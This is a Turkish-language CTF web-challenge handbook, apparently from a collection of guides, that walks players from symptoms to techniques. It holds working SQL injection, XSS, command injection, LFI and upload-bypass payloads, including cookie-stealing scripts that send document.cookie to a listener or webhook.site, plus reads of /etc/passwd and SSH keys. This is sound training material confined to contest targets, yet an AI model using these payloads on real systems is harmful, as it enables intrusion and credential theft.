# Web — CTF El Rehberi

Sana bir web sitesi adresi verilir. Açığın adını bilmene gerek yok: **ekranda ne gördüğüne bak**, o maddedeki adımları sırayla dene. Kolay soruların çoğu yalnızca tarayıcıyla çözülür.

> Bunları **yalnızca yarışmanın verdiği adreste** dene. Örnek adres: `http://challenge.site`

> **⚠️ Komutlarda `yarismaformati` yazan yere girdiğin yarışmanın flag formatını yaz.** Örneğin `stmctf{`, `bayraksende{`, `mebrobot{`.

## Ne görüyorsun?

**Her soruda önce [ilk 2 dakika](#her-soruda-ilk-2-dakika) listesini yap.** Sonra ekranına uyan maddeye git. Birden fazlası uyuyorsa yukarıdan aşağı hepsini dene.

| Ekranda ne var? | Git |
|---|---|
| Site hiç açılmıyor, hata veriyor veya bomboş | [A](#a-site-açılmıyor-veya-bomboş) |
| Giriş (login) sayfası | [B](#b-giriş-login-sayfası-var) |
| Kayıt ol (register) sayfası | [C](#c-kayıt-ol-register-var) |
| Giriş yaptım, içerideyim | [D](#d-giriş-yaptım-içerideyim) |
| Yazı yazılan bir kutu: arama, yorum, isim, ping | [E](#e-yazı-yazılan-bir-kutu-var) |
| Adres çubuğunda `?id=5`, `?page=`, `/user/3` | [F](#f-adres-çubuğunda-değer-var) |
| Çerez var | [G](#g-çerez-var) |
| Dosya veya resim yükleme | [H](#h-dosya-yükleniyor) |
| "Yalnızca yönetici", "yalnızca telefondan" gibi bir yasak | [I](#i-giremezsin-diyor) |
| Yazılım adı veya sürümü: WordPress, `v2.3.1` | [J](#j-yazılım-adı-veya-sürümü-var) |
| Ürün, fiyat, kupon, para | [K](#k-alışveriş-para-kupon-var) |
| Yalnızca yazı veya resim var, tıklanacak yer yok | [L](#l-tıklanacak-hiçbir-şey-yok) |
| Soruyla birlikte kod verildi (`.zip`, `Dockerfile`, `app.py`) | [18](#18-kaynak-kod-verildiyse) |

> **Tek kural: Bir şey değiştir, cevaba bak.** Sayfa farklı davrandıysa doğru yerdesin, orada kal.

### Her soruda: ilk 2 dakika

- [ ] **Kaynak kod:** `Ctrl+U` → `Ctrl+F` ile yarışmanın flag formatını, `<!--` ve `password` kelimesini ara.
- [ ] **Gizli sayfa listesi:** Adresin sonuna `/robots.txt` yaz. `Disallow` satırındaki sayfaları aç.
- [ ] **Çerezler:** `F12` → `Application` (Firefox'ta `Storage`) → `Cookies`. Bir şey varsa [G](#g-çerez-var)
- [ ] **Site neyle yapılmış?** [Wappalyzer](https://www.wappalyzer.com/) eklentisine tıkla. Sürüm yazıyorsa [J](#j-yazılım-adı-veya-sürümü-var), yalnızca dil yazıyorsa (PHP, Python) [4](#4-site-hangi-dille-yazılmış)
- [ ] **Her yere tıkla:** Bütün linkleri aç, bütün formları bir kez normal doldur. Sitenin ne yaptığını anla.

Ayrıntısı: [1. Tarayıcıyla bak](#1-tarayıcıyla-bak)

### A. Site açılmıyor veya bomboş

| Gördüğün | Yap |
|---|---|
| "Bu siteye ulaşılamıyor" | Adresin başını `http://` yap (`https` değil). Verilen port numarasını yaz: `http://challenge.site:8080`. Yarışma VPN istiyorsa bağlı mısın? |
| Adres `abc.local` gibi bir ada dönüyor, açılmıyor | O adı bilgisayarına tanıt: `echo '10.0.2.5 abc.local' \| sudo tee -a /etc/hosts` (IP yerine sorunun IP'sini yaz) |
| `404 Not Found`, boş sayfa, "It works!", Apache veya nginx sayfası | Asıl site başka bir adreste. Aşağıdan devam et |
| `403 Forbidden` | Sayfa var, seni almıyor: [I](#i-giremezsin-diyor) |
| `500`, uzun hata yazısı | Hatayı sonuna kadar oku → [Hata mesajı ne diyor?](#hata-mesajı-ne-diyor) |
| `Index of /` ve dosya listesi | Bütün dosyaları tek tek aç |

**Asıl sayfayı bulmak için:**

1. Terminalde `curl -i http://challenge.site/` yaz. Tarayıcının göstermediği yönlendirmeyi (`Location:`) ve başlıkları görürsün.
2. Elle dene: `/robots.txt`, `/index.php`, `/index.html`, `/login`, `/admin`, `/flag`, `/.git/HEAD`
3. **Dizin taraması serbest mi?** Kurallara bak.

| | |
|---|---|
| Serbest | `gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt` → [5](#5-dizin-ve-dosya-keşfi) |
| Yasak veya emin değilsin | Tarama yapma, yöneticiye sor. [Elle karşılıkları](#otomatik-tarama-yasaksa) |

### B. Giriş (login) sayfası var

| Sıra | Dene | Olursa |
|---|---|---|
| 1 | `Ctrl+U` ve `.js` dosyaları | Parola veya kullanıcı adı orada yazıyor olabilir |
| 2 | **Kayıt ol** linki var mı? Yoksa `/register`, `/signup`, `/kayit` | Kayıt ol, gir → [C](#c-kayıt-ol-register-var) |
| 3 | Hazır parolalar: `admin:admin`, `admin:password`, `admin:123456`, `test:test`, `guest:guest` | Girdin → [D](#d-giriş-yaptım-içerideyim) |
| 4 | Kullanıcı adına `'` | Hata verirse veya sayfa bozulursa SQL Injection var |
| 5 | Kullanıcı adına `admin'-- -`, parolaya `123` | Girdin. Olmadıysa [6](#giriş-formunu-atlatma)'daki diğer satırlar |
| 6 | Yanlış kullanıcı adı ve yanlış parola mesajları farklı mı? | "Böyle bir kullanıcı yok" demiyorsa o ad **vardır**, not et |
| 7 | "Şifremi unuttum" linki | Gelen adreste `?user=` veya basit bir sayı varsa değiştir |
| 8 | Çerezler | [G](#g-çerez-var) |
| 9 | Hiçbiri | Parola denetme (yasak değilse) → [16](#16-giriş-ekranı) |

Sayfada program adı yazıyorsa Google'da `PROGRAM default password` arat.

### C. Kayıt ol (register) var

1. **Normal kayıt ol ve gir.** Soruların çoğunda asıl açık içeridedir → [D](#d-giriş-yaptım-içerideyim)
2. Kullanıcı adını ekranda gösteriyor mu? `{{7*7}}` adıyla kayıt ol. İçeride `49` yazıyorsa [SSTI](#11-ssti). `<b>test</b>` adı kalın çıkıyorsa [XSS](#7-xss).
3. `admin` adıyla kayıt ol. "Zaten var" diyorsa hedefin odur. `Admin` veya `admin ` (sonunda boşluk) dene.
4. Kayıt isteğini [Burp](#3-burp-suite) ile yakala, sonuna `&role=admin` veya `&admin=1` ekle.

### D. Giriş yaptım, içerideyim

| Bak | Yap |
|---|---|
| Çerez değişti mi? | [G](#g-çerez-var) |
| Adreste veya profil sayfasında numaran var mı? (`/user/7`) | `1`, `0`, `6` yap. Başkasının sayfası açılırsa [IDOR](#14-idor-ve-yetki) |
| `/admin`, `/panel`, `/dashboard` | Açılmıyorsa [I](#i-giremezsin-diyor) |
| Yeni kutular (mesaj, not, arama) | [E](#e-yazı-yazılan-bir-kutu-var) |
| Profil resmi | [H](#h-dosya-yükleniyor) |
| Çıkış yapıp aynı adresi aç | Hâlâ açılıyorsa giriş kontrolü yok, diğer adresleri de böyle dene |

### E. Yazı yazılan bir kutu var

Arama, yorum, isim, mesaj, hesap makinesi fark etmez. Önce `merhaba` yaz, ne olduğuna bak. Sonra bunları **tek tek** yaz:

| Sıra | Yaz | Böyle olursa | Açık |
|---|---|---|---|
| 1 | `'` | Hata verdi, sayfa bozuldu | [SQL Injection](#6-sql-injection) |
| 2 | `{{7*7}}` | `49` yazdı | [SSTI](#11-ssti) |
| 3 | `<b>test</b>` | **Kalın** yazdı | [XSS](#7-xss) |
| 4 | `; id` | `uid=33(www-data)` gibi bir yazı geldi | [Command Injection](#8-command-injection) |

**Kutunun ne istediği de ipucudur:**

| Kutu bunu istiyor | Önce bunu dene |
|---|---|
| IP, "ping atalım", alan adı | `127.0.0.1; ls` → [Command Injection](#8-command-injection) |
| Link, "sayfayı getirelim", resim adresi | `http://127.0.0.1/` → [SSRF](#12-ssrf) |
| "Yöneticiye mesaj", "hatayı bildir" | `<b>test</b>` → [XSS](#7-xss), flag yöneticinin çerezindedir |
| Dosya adı | `../../../../etc/passwd` → [LFI](#9-lfi-dosya-okuma) |
| XML | [XXE](#13-xxe) |
| Parola veya anahtar, siteye istek gitmiyor | Cevap `.js` dosyasında: [19](#19-karışık-javascript) |

**Kutu izin vermiyorsa** (kısa, kapalı, yalnızca sayı): sağ tık → `İncele` → `maxlength`, `disabled` veya `type="number"` yazısını sil.

### F. Adres çubuğunda değer var

| Gördüğün | Yaz | Böyle olursa |
|---|---|---|
| `?id=5`, `/user/3`, `/fatura/12` | `0`, `1`, `2`, `9999` | Başkasının sayfası açılırsa [IDOR](#14-idor-ve-yetki) |
| `?id=5` | `5'` | Hata verirse [SQL Injection](#6-sql-injection) |
| `?page=about.php`, `?file=`, `?lang=tr` | `../../../../etc/passwd` | `root:x:0:0` görünürse [LFI](#9-lfi-dosya-okuma) |
| `?url=`, `?link=`, `?img=http...` | `http://127.0.0.1/` | İç sayfa gelirse [SSRF](#12-ssrf) |
| `?name=ali`, `?ad=` | `{{7*7}}`, sonra `<b>test</b>` | [SSTI](#11-ssti), [XSS](#7-xss) |
| `?admin=false`, `?debug=0` | `true`, `1` | Yeni bir şey çıkarsa oku |
| `?id=MTI=` gibi garip yazı | CyberChef'te `From Base64` | Çöz, değiştir, geri çevir |
| `?next=`, `?redirect=` | [17](#17-diğer-tarzlar) | |

Yazdığın satır çalışmıyorsa adres çubuğu işaretleri bozmuştur: `#` yerine `%23`, `&` yerine `%26`, boşluk yerine `%20` yaz.

### G. Çerez var

`F12` → `Application` (Firefox'ta `Storage`) → `Cookies`. Değere çift tıkla, değiştir, sayfayı yenile.

| Çerez böyleyse | Yap |
|---|---|
| `admin=0`, `role=user`, `giris=false` | `1`, `admin`, `true` yap |
| `dXNlcg==` gibi harf ve sayı, sonunda `=` olabilir | Base64: CyberChef'te çöz, değiştir, `To Base64` ile geri çevir |
| `eyJhbGci` veya `eyJ0eXAi` ile başlıyor | [JWT](#15-jwt-ve-çerezler) |
| Adı `session`, `eyJ` veya `.eJ` ile başlıyor | [Flask çerezi](#flask-çerezi) (Python sitesi) |
| 32 veya 64 karakter, yalnızca `0-9` ve `a-f` | Hash: [CrackStation](https://crackstation.net/). `admin` kelimesinin aynı hash'ini yaz |
| `PHPSESSID`, `connect.sid`, `JSESSIONID` | Değiştirmeye uğraşma, rastgeledir. Ama sitenin dilini söyler: [4](#4-site-hangi-dille-yazılmış) |
| Başka bir şey | [Diğer çerezler](#diğer-çerezler) |

Aynı yerde `Local Storage` bölümüne de bak.

### H. Dosya yükleniyor

1. Küçük, gerçek bir resim yükle. **Nereye gitti?** Resme sağ tık → yeni sekmede aç, adresine bak.
2. Site PHP mi? ([4](#4-site-hangi-dille-yazılmış)) PHP ise zararsız deneme dosyasını yükle: [10](#10-dosya-yükleme). `49` yazarsa doğru yoldasın.
3. Kabul etmiyorsa [10](#10-dosya-yükleme)'daki engel tablosu.
4. Yalnızca SVG, DOCX veya XML alıyorsa [XXE](#13-xxe).
5. Yüklediğin resmin bilgilerini gösteriyorsa açık dosya adında veya EXIF'te olabilir: dosya adını `test'.jpg` ve `{{7*7}}.jpg` yap.

### I. "Giremezsin" diyor

| Yazan | Yap |
|---|---|
| "Yönetici değilsin" | Çerez → [G](#g-çerez-var) |
| "Yalnızca telefondan", "yalnızca X tarayıcısı", "yalnızca bizim siteden", "yalnızca yerelden" | Burp'te bir satır ekle → [3](#3-burp-suite)'teki tablo |
| `403 Forbidden`, `401 Unauthorized` | [14](#14-idor-ve-yetki)'ün sonundaki yollar |
| "Bu yöntem kabul edilmiyor", `405` | Burp'te `GET` yerine `POST` → [3](#3-burp-suite) |
| Düğme gri, tıklanmıyor | Sağ tık → `İncele` → `disabled` yazısını sil |

### J. Yazılım adı veya sürümü var

**Sürümü bul:** Wappalyzer, sayfanın en altı, kaynak koddaki `generator` satırı, `/readme.html`, `/CHANGELOG.txt`, `F12` → `Network` → ilk satır → `Server` ve `X-Powered-By`.

**Sonra ara:**

1. Google: `AD SURUM vulnerability` ve `AD SURUM CVE`
2. Terminal, internetsiz çalışır: `searchsploit AD SURUM` → [nasıl okunur?](VM_Linux.md#52-searchsploit-ile)
3. WordPress ise → [17](#17-diğer-tarzlar)

Yalnızca çok eski sürümler işe yarar. Her şey güncelse açık yazılımda değil, soruyu hazırlayanın yazdığı sayfadadır: [E](#e-yazı-yazılan-bir-kutu-var), [F](#f-adres-çubuğunda-değer-var).

### K. Alışveriş, para, kupon var

1. Miktarı `-1`, `0`, `0.01`, `99999999` yap. Kutu izin vermiyorsa Burp ile değiştir.
2. İsteğin içinde **fiyat** da gidiyor mu? Burp'te bak, `1` yap.
3. Kuponu iki kez kullan. "Kullanıldı" diyorsa [aynı anda çok istek](#17-diğer-tarzlar) (yasak değilse).
4. Bakiyen çerezde mi? [G](#g-çerez-var)

### L. Tıklanacak hiçbir şey yok

1. [İlk 2 dakika](#her-soruda-ilk-2-dakika) listesini eksiksiz yaptın mı? Cevap genelde oradadır.
2. Sayfadaki yazıyı oku: tarayıcı adı, robot, çerez, kurabiye, dil, tarih gibi bir kelime geçiyorsa ipucudur → [3](#3-burp-suite)'teki tablo.
3. `F12` → `Network` → sayfayı yenile → her satırın `Headers` bölümüne bak.
4. Bütün `.js` ve `.css` dosyalarını aç. Kod karışıksa [19](#19-karışık-javascript).
5. Sayfayı kaydedip [FlagLens'e ver](#1-tarayıcıyla-bak).
6. Resimleri indir: [Stego rehberi](Stego.md)
7. Gizli sayfa ara: [A](#a-site-açılmıyor-veya-bomboş)

## Otomatik tarama yasaksa

**Önce yarışmanın kurallarını oku.** Otomatik araçlar siteye saniyede yüzlerce istek gönderir, yöneticiler bunu kayıtlarda görür ve takımını eleyebilir. Emin değilsen yöneticilere sor.

| Siteye çok istek gönderir | Tek tek istek gönderir | Siteye hiç bağlanmaz |
|---|---|---|
| `gobuster`, `ffuf`, `sqlmap`, `hydra`, `nikto`, `wpscan`, `sstimap`, `git-dumper`, `seq` ve `xargs` ile yazılan döngüler | Tarayıcı, Burp `Repeater`, tek bir `curl` | CyberChef, `john`, `flask-unsign`, FlagLens, indirdiğin kodu okumak |

Birinci sütun yasaksa bunları yap:

| Yasak olan | Elle karşılığı |
|---|---|
| `gobuster`, `ffuf` | [1](#1-tarayıcıyla-bak)'deki adres listesi, `robots.txt`, `sitemap.xml`, `.js` dosyalarının içindeki adresler |
| `sqlmap` | [6](#6-sql-injection)'daki giriş satırları ve `Elle: UNION` |
| `hydra` | [B](#b-giriş-login-sayfası-var) maddesindeki hazır parolalar. Yarışmada parola genelde sitede bir yerde yazar |
| `nikto`, `wpscan` | Sayfa altındaki sürüm yazısı, Wappalyzer, Google |
| `sstimap` | [11](#11-ssti)'deki satırlar |

**Kod verildiyse** siteyi kendi bilgisayarında çalıştır ([18](#18-kaynak-kod-verildiyse)). Orası senin, istediğin aracı kullanabilirsin. Çalışan isteği bulunca asıl siteye bir kez gönderirsin.

## Yarışmadan önce kur

```bash
sudo apt install burpsuite gobuster ffuf sqlmap hydra nikto wpscan webshells pipx
pipx install git-dumper
pipx install 'flask-unsign[wordlist]'
git clone https://github.com/swisskyrepo/PayloadsAllTheThings
```

Sonuncusu her açık türü için hazır örnekler içerir, internet kapalıyken çok işe yarar.

Tarayıcına [Wappalyzer](https://www.wappalyzer.com/) eklentisini de ekle.

## Türünü biliyorsan doğrudan git

| | | |
|---|---|---|
| [SQL Injection](#6-sql-injection) | [XSS](#7-xss) | [Command Injection](#8-command-injection) |
| [LFI, dosya okuma](#9-lfi-dosya-okuma) | [Dosya yükleme](#10-dosya-yükleme) | [SSTI](#11-ssti) |
| [SSRF](#12-ssrf) | [XXE](#13-xxe) | [IDOR ve yetki](#14-idor-ve-yetki) |
| [JWT ve çerez](#15-jwt-ve-çerezler) | [Giriş ekranı](#16-giriş-ekranı) | [Diğer tarzlar](#17-diğer-tarzlar) |
| [Kaynak kod verildiyse](#18-kaynak-kod-verildiyse) | [Karışık JavaScript](#19-karışık-javascript) | [Örnek çözümler](#20-örnek-çözümler) |

## 1. Tarayıcıyla bak

| Nereye? | Nasıl? | Ne arıyorsun? |
|---|---|---|
| Kaynak kod | `Ctrl+U`, sonra `Ctrl+F` | **Yarışmanın flag formatı** (`stmctf{` gibi), `flag`, `<!--`, `password`, `admin`, `hidden` |
| JavaScript dosyaları | Kaynak koddaki `.js` bağlantılarına tıkla | Parola, gizli adres, `if (...)` kontrolü |
| Gizli sayfalar | Adresin sonuna `/robots.txt` yaz | `Disallow` satırındaki sayfaları aç |
| Çerezler | `F12` → `Application` (Firefox'ta `Storage`) → `Cookies` | `admin=0`, `role=user`, Base64 metin |
| Gelen cevaplar | `F12` → `Network` → sayfayı yenile → ilk satır → `Headers` | `X-Flag` gibi garip başlıklar |
| Konsol | `F12` → `Console` | Yazılmış mesajlar |
| Bütün dosyalarda arama | `F12` → `Ctrl+Shift+F` | Flag formatı, `admin`, `api`, `secret`, `atob` |
| Sayfanın hafızası | `F12` → `Application` → `Local Storage` | `role`, `token`, Base64 metin |

**Sayfayı kaydet, FlagLens'e ver.** Siteye bağlanmaz, yalnızca kaydettiğin dosyalara bakar. Yorumlardaki ve `.js` dosyalarındaki kodlanmış yazıları kendisi çözer:

Sayfada `Ctrl+S` → `Web Sayfası, Tamamı` seç, `site` adında bir klasöre kaydet. Sonra:

```bash
flaglens quick site yarismaformati
```

Kurulumu: [FlagLens](MyCtfTools/FlagLens/README.md)

**Sayfa hemen başka yere atlıyorsa** aradaki sayfayı kaçırırsın. Terminalde bak, `curl` atlamaz:

```bash
curl -i http://challenge.site/
```

**Şu adresleri de elle dene:**

```text
/robots.txt   /sitemap.xml   /admin   /login   /flag   /flag.txt
/backup   /backup.zip   /index.php.bak   /index.php~   /.git/HEAD   /.env
```

## 2. Siteyi kullan ve değerleri değiştir

- Adreste `?id=5` varsa `0`, `1`, `2`, `-1`, `9999` dene. Başkasının sayfası açılabilir.
- Adreste `/user/3` gibi bir sayı varsa aynısını yap.
- Fiyat, miktar gibi alanlara `-1` veya `0` yaz.
- Formdaki uzunluk sınırını kaldır: kutuya sağ tık → `İncele` → `maxlength` veya `disabled` yazısını sil.
- Giriş yaptıysan çıkış yapıp aynı adresi tekrar aç. Açılıyorsa yetki kontrolü yoktur.
- Gizli alanlara bak: `<input type="hidden" name="admin" value="0">` → `1` yap, formu gönder.

## 3. Burp Suite

Tarayıcıda göremediğin ve değiştiremediğin istekler için. Kali'de hazır gelir.

1. `burpsuite` aç → `Proxy` → `Open browser`. Açılan tarayıcıda siteye gir.
2. `Proxy > HTTP history` listesinde isteklere bak.
3. İlginç isteğe sağ tıkla → `Send to Repeater`.
4. `Repeater` sekmesinde değeri değiştir, `Send` bas, cevabı oku.

**Repeater'da neyi değiştireyim?**

| Soru bunu diyorsa | Değiştir veya ekle |
|---|---|
| "Yalnızca telefondan girilir", "yalnızca X tarayıcısı" | `User-Agent:` satırı |
| "Yalnızca bizim siteden gelenler" | `Referer: http://challenge.site` |
| "Yalnızca sunucunun kendisi", "localhost" | `X-Forwarded-For: 127.0.0.1` |
| "Yönetici değilsin" | `Cookie:` satırı |
| "Bu yöntem kabul edilmiyor" | Baştaki `GET` yerine `POST`, `PUT` veya `HEAD` |
| "Yalnızca İsveç'ten", "bizim dilimizi konuşanlar" | `Accept-Language: sv` (Türkçe için `tr`) |
| "Yalnızca 2018'de çalışır" | `Date: Mon, 01 Jan 2018 10:00:00 GMT` |
| "Takip edilmek istemeyenler" | `DNT: 1` |
| "JSON bekleniyor" | `Content-Type: application/json`, gövdeye `{"ad":"deger"}` |

Yeni satırı `Host:` satırının altına ekle. Gövde ile başlıklar arasında **bir boş satır** kalmalı, yoksa istek bozulur.

Terminalden de yapılır:

```bash
curl -i http://challenge.site/
curl -A 'iPhone' -H 'X-Forwarded-For: 127.0.0.1' -b 'admin=1' http://challenge.site/
```

## 4. Site hangi dille yazılmış?

Hangi satırların işe yarayacağını bu belirler. `F12` → `Network` → ilk satır → `Headers` bölümüne ve çerez adına bak.

| Gördüğün | Dil | Önce dene |
|---|---|---|
| `PHPSESSID` çerezi, `.php`, `X-Powered-By: PHP` | PHP | [LFI](#9-lfi-dosya-okuma), [dosya yükleme](#10-dosya-yükleme), [SQL Injection](#6-sql-injection) |
| `Server: Werkzeug`, `Server: gunicorn`, `session` çerezi | Python (Flask) | [SSTI](#11-ssti), [Flask çerezi](#flask-çerezi) |
| `X-Powered-By: Express`, `connect.sid` çerezi, `Cannot GET /abc` yazısı | Node.js | [JWT](#15-jwt-ve-çerezler), MongoDB girişi ([6](#6-sql-injection) sonu), `__proto__` ([17](#17-diğer-tarzlar)) |
| `JSESSIONID` çerezi, `Whitelabel Error Page` | Java | [XXE](#13-xxe), [SSRF](#12-ssrf) |
| `csrftoken` çerezi, sarı hata sayfası | Python (Django) | Hata sayfasındaki adres listesi, [IDOR](#14-idor-ve-yetki) |

### Hata mesajı ne diyor?

Bilerek saçma bir değer yaz (`'`, `abc`, boş) ve mesajı **sonuna kadar oku**:

| Mesajda bu varsa | Anlamı |
|---|---|
| `You have an error in your SQL syntax`, `SQLSTATE` | MySQL, [SQL Injection](#6-sql-injection) var |
| `sqlite3.OperationalError`, `unrecognized token` | SQLite, tablo adları `sqlite_master` içinde |
| `failed to open stream`, `include(` | [LFI](#9-lfi-dosya-okuma) var, dosyanın yolu da yazar |
| `jinja2.exceptions`, `TemplateSyntaxError` | [SSTI](#11-ssti) var |
| `Traceback`, dosya yolu, kod satırı | Kodun bir parçasını görüyorsun: değişken adlarını ve gizli adresleri not et |

**Elindeki örnekler yetmediyse:** Uzun listeler ve hepsini otomatik deneyen komutlar → [Wordlistler](Wordlistler/README.md#web-payload-listeleri). Türün adını [PortSwigger Academy](https://portswigger.net/web-security/all-topics) sayfasında aç.

## 5. Dizin ve dosya keşfi

Linki olmayan gizli sayfaları bulur. **Kurallarda yasaksa kullanma**, siteye çok istek gönderir.

```bash
# Önce bu
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt

# Uzantılarla
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip,html

# Bulduğun klasörün içini de tara
gobuster dir -u http://challenge.site/admin -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

| Çıktı | Yap |
|---|---|
| `200` | Tarayıcıda aç |
| `301`, `302` | Klasör veya yönlendirme. Aç, içini de tara |
| `401`, `403` | Yasak ama **var**. Altını tara, [14](#14-idor-ve-yetki)'teki yolları dene |
| `500` | Sayfa çöktü. Eksik parametre istiyor olabilir |
| Her adrese `200` | Çıkan sayfanın boyutunu ekle: `--exclude-length 1234` |

**Çıkmadıysa:** Türkçe sayfa adları, yedek dosyalar ve gizli parametreler → [Wordlistler](Wordlistler/README.md#web-gizli-sayfa-bulma)

**Alt alan adı** (soru `admin.challenge.site` gibi bir şey ima ediyorsa):

```bash
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://challenge.site -H 'Host: FUZZ.challenge.site' -ac
```

Bulduğunu `/etc/hosts` dosyasına ekle: `echo '10.0.2.5 admin.challenge.site' | sudo tee -a /etc/hosts`

**Bilinen eksikleri tara:** `nikto -h http://challenge.site`

### `.git` klasörü açıksa

`/.git/HEAD` adresi `ref:` ile başlayan bir yazı gösteriyorsa sitenin kodunu indir:

```bash
git-dumper http://challenge.site/.git/ kod
cd kod
git log -p | grep -iE 'yarismaformati{|flag{|password|secret'
```

Devamı: [Misc rehberi, Git deposu](Misc.md#6-git-deposu)

## 6. SQL Injection

Site, yazdığını veritabanı sorgusuna katıyor. `'` yazınca hata çıkması en belirgin işarettir.

### Giriş formunu atlatma

Kullanıcı adına sırayla yaz, parolaya rastgele bir şey yaz:

```text
admin'-- -
admin'#
' OR 1=1-- -
admin' or '1'='1'-- -
" OR 1=1-- -
```

Olmadıysa kullanıcı adına `admin`, **parolaya** `' OR '1'='1` yaz.

### Otomatik: sqlmap (yasak değilse)

```bash
# Adreste ?id=1 gibi bir şey varsa
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch --dbs
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch -D VERITABANI --tables
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch -D VERITABANI -T TABLO --dump

# Form varsa
sqlmap -u 'http://challenge.site/login.php' --data 'username=a&password=b' --batch --dbs

# Giriş yaptıktan sonraki bir sayfaysa çerezini de ver
sqlmap -u 'http://challenge.site/urun.php?id=1' --cookie 'PHPSESSID=abc123' --batch --dbs
```

- `information_schema`, `mysql`, `test` dışındaki veritabanına bak.
- Bir şey bulamazsa sonuna `--level 3 --risk 2` ekle. Yazdığın engelleniyorsa `--tamper=space2comment` ekle.

### Elle: UNION

**1. Kaç sütun var?** Hata verene kadar artır. `4` hata verdiyse 3 sütun vardır.

```text
?id=1 order by 3
?id=1 order by 4
```

**2. Hangi sütun ekranda görünüyor?** Sayfada `2` veya `3` yazısını ara.

```text
?id=-1 union select 1,2,3
```

**3. Görünen sayının yerine istediğini yaz.** (Örnekte `2`)

```text
?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()
?id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='kullanicilar'
?id=-1 union select 1,group_concat(kadi,':',parola),3 from kullanicilar
```

| Durum | Değişiklik |
|---|---|
| Kutuya yazı giriliyor (arama gibi) | Başına `'`, sonuna `-- -` koy: `' union select 1,2-- -` |
| `information_schema` hata veriyor (SQLite) | `' union select group_concat(sql),2 from sqlite_master-- -` |
| Boşluk engelli | Boşluk yerine `/**/` |
| `union`, `select` engelli | `UnIoN SeLeCt` |
| Hata da sonuç da görünmüyor | `1 and 1=1` ile `1 and 1=2` farklı sayfa veriyorsa açık vardır, sqlmap kullan |

Çıkan parola uzun ve anlamsızsa hash'tir: [CrackStation](https://crackstation.net/) sayfasına yapıştır.

**Site MongoDB kullanıyorsa** (NoSQL): Burp'te `username=admin&password[$ne]=x` gönder. İstek JSON ise: `{"username":"admin","password":{"$ne":null}}`

## 7. XSS

Yazdığın kod sayfayı açan kişinin tarayıcısında çalışır. Sırayla dene, ekranda uyarı kutusu çıkarsa oldu:

```text
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><img src=x onerror=alert(1)>
" autofocus onfocus=alert(1) x="
```

Kaynağa bak (`Ctrl+U`), yazdığın nereye düşmüş?

| Yazdığın burada | Kullan |
|---|---|
| Düz metin içinde | İlk üç satır |
| `value="..."` içinde | `">` ile başlayan satır, olmazsa son satır |
| `<script>` içinde, tırnak arasında | `';alert(1);//` |
| `script` kelimesi siliniyor | `<img ...>` veya `<ScRiPt>` |

**Flag nerede?**

- Uyarı kutusu çıkınca flag kendiliğinden gösterilebilir.
- Soru "yönetici mesajını okuyacak" diyorsa flag **yöneticinin çerezindedir**. Çerezi kendine gönderttir:

1. Kendi bilgisayarında dinle: `python3 -m http.server 8000`
2. IP adresini öğren: `ip a` (örnekte `10.0.2.4`)
3. Mesaj olarak gönder:

```text
<script>fetch('http://10.0.2.4:8000/?c='+document.cookie)</script>
<img src=x onerror="fetch('http://10.0.2.4:8000/?c='+document.cookie)">
```

4. Terminalde `GET /?c=flag=...` satırını bekle. Gelen değeri kendi çerezine yazman gerekebilir.

Site internetteyse sana ulaşamaz; IP yerine [webhook.site](https://webhook.site/) sayfasının verdiği adresi yaz.

## 8. Command Injection

Site yazdığını terminal komutuna katıyor. Sırayla dene:

```text
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 && id
127.0.0.1 || id
$(id)
"; id; "
```

`uid=33(www-data)` gibi bir yazı gelirse oldu. `id` yerine sırayla:

```text
ls -la
ls -la /
cat flag.txt
find / -name '*flag*' 2>/dev/null
```

| Durum | Yap |
|---|---|
| Boşluk engelli | `cat${IFS}flag.txt` veya `cat<flag.txt` |
| `cat` engelli | `tac flag.txt`, `head flag.txt`, `c'a't flag.txt` |
| `flag` engelli | `cat fl*`, `cat f?ag.txt` |
| `;` engelli | `\|`, `&&`, `%0a` (Burp'te) |
| Çıktı görünmüyor | `; sleep 5` yaz. Sayfa 5 saniye geç açılıyorsa çalışıyor demektir. Sonra `; ls > cikti.txt` yaz, tarayıcıda `/cikti.txt` aç |
| Makineyi ele geçirmen gerekiyor | [Reverse shell](ReverseShell.md) |

## 9. LFI (dosya okuma)

```text
?page=../../../../etc/passwd
?page=../../../../flag.txt
?page=/etc/passwd
?page=....//....//....//....//etc/passwd
?page=..%252f..%252f..%252f..%252fetc/passwd
```

**Sayfanın kaynak kodunu oku** (PHP). Base64 gelir, CyberChef'te çöz, içinde parola veya flag ara:

```text
?page=php://filter/convert.base64-encode/resource=index.php
?page=php://filter/convert.base64-encode/resource=config.php
```

Sonuna kendisi `.php` ekliyorsa `resource=config` yaz.

**Hangi dosyaya bakayım?**

| Dosya | Neden? |
|---|---|
| `/flag`, `/flag.txt`, `/var/www/html/flag.txt`, `/home/KULLANICI/flag.txt` | Flag |
| `/etc/passwd` | Kullanıcı adları |
| `/proc/self/environ`, `/proc/self/cmdline` | Ortam değişkenlerinde flag, çalışan programın adı |
| `config.php`, `.env`, `app.py`, `../app.py` | Parola ve gizli anahtar |
| `/home/KULLANICI/.ssh/id_rsa` | SSH ile giriş |

Hepsini otomatik dene: [Wordlistler](Wordlistler/README.md#web-payload-listeleri) içindeki `lfi.txt` ve `linux_dosyalari.txt`

## 10. Dosya yükleme

**1. Zararsız bir dosyayla dene.** Yükledikten sonra tarayıcıda aç, `49` yazıyorsa PHP çalışıyordur:

```bash
echo '<?php echo 7*7; ?>' > deneme.php
```

**Dosyam nereye gitti?** Yükleme mesajını oku, resme sağ tık → yeni sekmede aç. Yoksa `/uploads/`, `/upload/`, `/files/`, `/images/`, `/yuklemeler/` dene.

**2. Kabul etmiyorsa sırayla:**

| Engel | Aşma |
|---|---|
| `.php` yasak | `.phtml`, `.php5`, `.phar`, `.pHp` uzantısını dene |
| Yalnızca `.jpg`, `.png` | `deneme.php.jpg`, `deneme.jpg.php` |
